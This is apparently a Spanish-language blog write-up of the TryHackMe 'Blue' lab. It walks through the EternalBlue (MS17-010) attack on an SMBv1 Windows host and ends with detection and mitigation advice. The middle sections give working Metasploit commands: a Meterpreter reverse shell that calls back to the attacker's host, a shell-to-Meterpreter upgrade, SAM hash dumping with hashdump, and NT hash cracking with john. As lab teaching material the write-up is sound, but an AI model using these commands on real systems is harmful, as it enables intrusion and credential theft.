---
title: "TryHackMe: Blue — EternalBlue (MS17-010) y el parche que nadie instaló"
excerpt: "Un Windows sin el parche de marzo de 2017. SMBv1, MS17-010 y una ejecución remota que entrega SYSTEM de una sola vez. La misma falla que movió a WannaCry, paso a paso y con la cara azul."
date: 2026-12-01
categories:
  - writeups
tags:
  - tryhackme
  - windows
  - smb
  - eternalblue
  - ms17-010
  - cve-2017-0144
  - metasploit
  - meterpreter
  - hashdump
  - mitre-t1210
  - purple-team
toc: true
toc_sticky: true
---

> ⚠️ **Lab autorizado.** Sala **Blue** de TryHackMe, máquina de práctica diseñada para ser
> explotada. IPs efímeras como placeholders (`<IP>`). No publico las flags ni la contraseña
> crackeada completa; muestro el método, no la respuesta.

## El objetivo

El segundo equipo del inventario: un **Windows antiguo**. La orden es saber si puede ser
comprometido y con qué nivel de acceso. Spoiler conceptual: esta falla **no necesita escalada**
— entrega **SYSTEM** directamente. Por eso es crítica, y por eso vale la pena entender la
historia detrás.

## Contexto: cuatro meses de 2017

- **14 mar 2017** — Microsoft publica **MS17-010** y corrige la falla.
- **abr 2017** — Shadow Brokers filtra **EternalBlue** (desarrollado por la NSA).
- **12 may 2017** — **WannaCry** lo usa como gusano: +300 000 equipos, 150 países.
- **27 jun 2017** — **NotPetya** lo combina con robo de credenciales.

Entre el parche y WannaCry pasaron **59 días**. El parche existía. Faltó instalarlo. Esa frase
—"funciona bien, nunca lo tocamos"— es el hallazgo número cero.

## 1. Reconocimiento

```bash
nmap -sS -p- -T4 -oN nmap/all.txt <IP>
nmap -sVC -p 135,139,445,3389 -oN nmap/serv.txt <IP>
```

Puertos típicos de Windows: **135/139/445 (SMB/MSRPC)**, **3389 (RDP)**, WinRM y un rango de
puertos efímeros. El objetivo: **445 (SMB)**. `nmap -sV` identifica un **Windows Server 2012 R2**
(TTL 128), y herramientas como `crackmapexec`/`netexec` confirman el detalle que lo condena:

```
(signing:False) (SMBv1:True)
```

## 2. Detección de la vulnerabilidad

El script de Nmap confirma MS17-010 sin explotar nada:

```bash
nmap -p445 --script smb-vuln-ms17-010 <IP>
```

```
| smb-vuln-ms17-010:
|   VULNERABLE: Remote Code Execution ... in Microsoft SMBv1 servers (ms17-010)
|   State: VULNERABLE
|   IDs:  CVE:CVE-2017-0143
```

![Nmap confirma MS17-010 VULNERABLE]({{ '/assets/images/writeups/blue-nmap-ms17010.jpg' | relative_url }})
*El script `smb-vuln-ms17-010` marca el host como VULNERABLE y cita CVE-2017-0143 — sin lanzar el exploit.*

> **Para el informe:** CVE-2017-0143 / **CVE-2017-0144** · CVSS ~8.1 (alto) · boletín
> **MS17-010** (14 mar 2017). Todo hallazgo se cita con su CVE, su CVSS y el parche que lo corrige.

## 3. Explotación con Metasploit

El exploit abre la puerta; el **payload** es lo que haces una vez dentro. Los separo a
propósito:

```
use exploit/windows/smb/ms17_010_psexec
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set RHOSTS <IP_objetivo>
set LHOST  <IP_kali>     # tu IP de la VPN (tun0): el objetivo sale hacia ti
set LPORT  4444
exploit
```

Resultado: `SYSTEM session obtained!` y una **sesión Meterpreter**. Confirmo el privilegio:

```
meterpreter > getuid
Server username: NT AUTHORITY\SYSTEM
```

![ms17_010_psexec abre una sesión Meterpreter como SYSTEM]({{ '/assets/images/writeups/blue-metasploit-system.jpg' | relative_url }})
*El módulo `ms17_010_psexec` entrega una sesión Meterpreter y `getuid` confirma `NT AUTHORITY\SYSTEM`: sin escalada.*

**Reverse vs bind:** uso `reverse_tcp` porque el objetivo sale hacia mí (los firewalls vigilan
lo que entra, rara vez lo que sale). **Staged vs non-staged:** `.../meterpreter/reverse_tcp`
(con `/`) viaja por etapas; `meterpreter_reverse_tcp` (con `_`) va completo de una vez.

### Nota: de una shell cualquiera a Meterpreter

Si el acceso inicial hubiera sido una shell plana (no Meterpreter), el puente es:

```
Ctrl+Z                                   # mandar la shell a segundo plano
use post/multi/manage/shell_to_meterpreter
set SESSION 1
run
```

Una shell te deja "hablar" con Windows; Meterpreter te da la caja de herramientas
(`hashdump`, `migrate`, etc.) encima de ese acceso.

## 4. Volcado y crackeo de credenciales

Ya como SYSTEM, vuelco los hashes NTLM de la SAM:

```
meterpreter > hashdump
Administrator:500:...:<hash NT>:::
Guest:501:...:<vacío>:::
<usuario>:1002:...:<hash NT>:::
```

El hash NT del usuario no-default no tiene sal, así que cae con diccionario:

```bash
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
# (o hashcat -m 1000)
```

La contraseña recuperada resultó ser una palabra débil de `rockyou` (la enmascaro: `al****22`).
Dato de reporte: el crackeo no prueba *quién* es nadie; prueba que **la contraseña era débil**.

## 5. Flags

Desde la sesión SYSTEM, localizo las tres flags:

```
dir C:\flag*.txt /s /b
```

Están en la raíz de `C:\`, en `C:\Windows\System32\config\` (la ubicación de la SAM) y en los
documentos del usuario. No publico los valores: resuélvelo tú. Los nombres de las flags, de
hecho, **cuentan la lección**: acceder a la máquina, el valor de la base SAM, y lo que esconde
la carpeta de un administrador.

## La cadena, de un vistazo

```
nmap → 445/SMBv1 → MS17-010 (CVE-2017-0144) → ms17_010_psexec → Meterpreter
     → NT AUTHORITY\SYSTEM → hashdump → crackeo del hash NT → flags
```

Sin escalada: la falla entrega SYSTEM de una vez.

## Purple team: cómo lo detecto y lo mitigo

**Detección (blue):**
- **Explotación de servicio remoto** (MITRE **T1210**). La firma de EternalBlue sobre SMBv1 es
  detectable por un **IDS/IPS** (Suricata/Snort tienen reglas MS17-010).
- Tráfico **SMBv1** en la red es, por sí solo, una bandera roja en 2026.
- Creación de servicios/procesos anómalos vía `psexec` → telemetría de EDR y eventos de Windows
  (Service Control Manager 7045).

**Mitigación (CIS / NIST):**
- **Instalar MS17-010.** Existía 59 días antes de WannaCry. La gestión de parches no es opcional.
- **Deshabilitar SMBv1** por completo: es antiguo, inseguro y casi nunca necesario.
- **Aislar o retirar sistemas sin soporte**: sin parches nuevos, la puerta no se puede cerrar.
- **Firewall: SMB solo donde se necesita** y **segmentar la red** — un gusano no salta a donde
  no hay ruta (así se cortaron WannaCry/NotPetya).
- **Contraseñas robustas**: el hash NT sin sal cae en segundos; una clave fuerte encarece el
  crackeo.
- **Monitorear y alertar**: un SIEM/IDS bien afinado ve la firma antes que el impacto.

## Conclusión

Blue no cayó por un hacker genial, sino por **un parche que nadie instaló**. La parte técnica
—EternalBlue, Meterpreter, `hashdump`— es espectacular, pero el hallazgo real es de gestión:
inventario, soporte y parcheo. El exploit es la consecuencia; la causa es el "nunca lo tocamos".
